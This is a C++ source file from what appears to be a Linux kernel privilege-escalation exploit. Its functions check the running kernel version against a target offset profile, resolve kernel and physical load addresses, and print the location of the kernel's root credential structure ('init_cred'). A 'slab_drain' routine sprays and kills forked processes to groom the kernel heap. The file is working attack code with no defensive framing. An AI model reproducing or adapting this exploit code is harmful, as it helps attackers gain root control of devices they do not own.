#include "attack/ops.hpp"
#include "support/fatal_error.hpp"
#include "session/exploit_session.hpp"
#include "support/native_resource.hpp"

#include <array>
#include <string_view>
#include <sys/utsname.h>

namespace lsprivilege::attack {
    void resolve_profile_addresses(void) {
        const uint64_t text_base =
                config::runtime_config_snapshot().write.kernel_text_base;
        if (session::g_exploit_session.profile.kernel_address_mode() ==
                    profile::KernelAddressMode::ImageText &&
            text_base == 0) {
            pr_error("profile requires image_text addressing; pass <text_hex>\n");
            throw FatalError{};
        }
        if (session::g_exploit_session.addresses.init(
                    &session::g_exploit_session.profile,
                    static_cast<uintptr_t>(text_base)) != 0)
            throw FatalError{};
        const char *mode =
                session::g_exploit_session.profile.kernel_address_mode() ==
                        profile::KernelAddressMode::ImageText
                        ? "image_text"
                        : "direct_map";
        pr_info("soc: %s; address_mode=%s; text_base=0x%016llx; kernel_phys_load=0x%llx\n",
                session::g_exploit_session.addresses.soc_name(&session::g_exploit_session.profile),
                mode,
                static_cast<unsigned long long>(text_base),
                (unsigned long long) session::g_exploit_session.addresses.phys_load());
        pr_info("init_cred image=%016zx alias=%016zx\n",
                (size_t) session::g_exploit_session.addresses.init_cred_image_addr(),
                (size_t) session::g_exploit_session.addresses.data_alias(
                    session::g_exploit_session.addresses.init_cred_image_addr()));
    }

    void install_profile(const profile::kernel_offsets &decoded) {
        struct utsname uts;
        if (uname(&uts) < 0) throw FatalError{};
        pr_info("kernel: %s\n", uts.release);
#ifdef TARGET_KERNEL_RELEASE
        if (std::string_view(uts.release) != TARGET_KERNEL_RELEASE) {
            pr_error("build requires kernel %s, got %s\n",
                     TARGET_KERNEL_RELEASE, uts.release);
            throw FatalError{};
        }
#endif
        if (!decoded.uname_r || std::string_view(decoded.uname_r) != uts.release) {
            pr_error("profile release mismatch: expected %s, got %s\n", uts.release,
                     decoded.uname_r ? decoded.uname_r : "<missing>");
            throw FatalError{};
        }
        session::g_exploit_session.profile = profile::TargetProfile::from(&decoded);
        pr_success("resolved profile loaded: %s\n",
                   session::g_exploit_session.profile.release());
        if (config::runtime_config_snapshot().apply_profile(&session::g_exploit_session.profile) != 0)
            throw FatalError{};
        config::runtime_config_snapshot().log();
        resolve_profile_addresses();
    }

    void slab_drain(void) {
        struct timespec up;
        clock_gettime(CLOCK_BOOTTIME, &up);
        const int32_t waves = (up.tv_sec > 60) ? 2 : 1;
        const int32_t batch = (up.tv_sec > 60) ? 64 : 32;
        for (int32_t wave = 0; wave < waves; wave++) {
            std::array<support::ChildProcess, 64> drain;
            int32_t n = 0;
            for (int32_t i = 0; i < batch; i++) {
                pid_t pid = fork();
                if (pid == 0) {
                    pause();
                    _exit(0);
                }
                if (pid > 0) {
                    if (n >= static_cast<int32_t>(drain.size())) break;
                    drain[static_cast<size_t>(n++)] = support::ChildProcess(pid);
                } else {
                    break;
                }
            }
            for (int32_t i = 0; i < n; i++)
                (void) drain[static_cast<size_t>(i)].terminate_and_wait(SIGKILL);
            sched_yield();
            usleep(20000);
        }
    }
} // namespace lsprivilege::attack
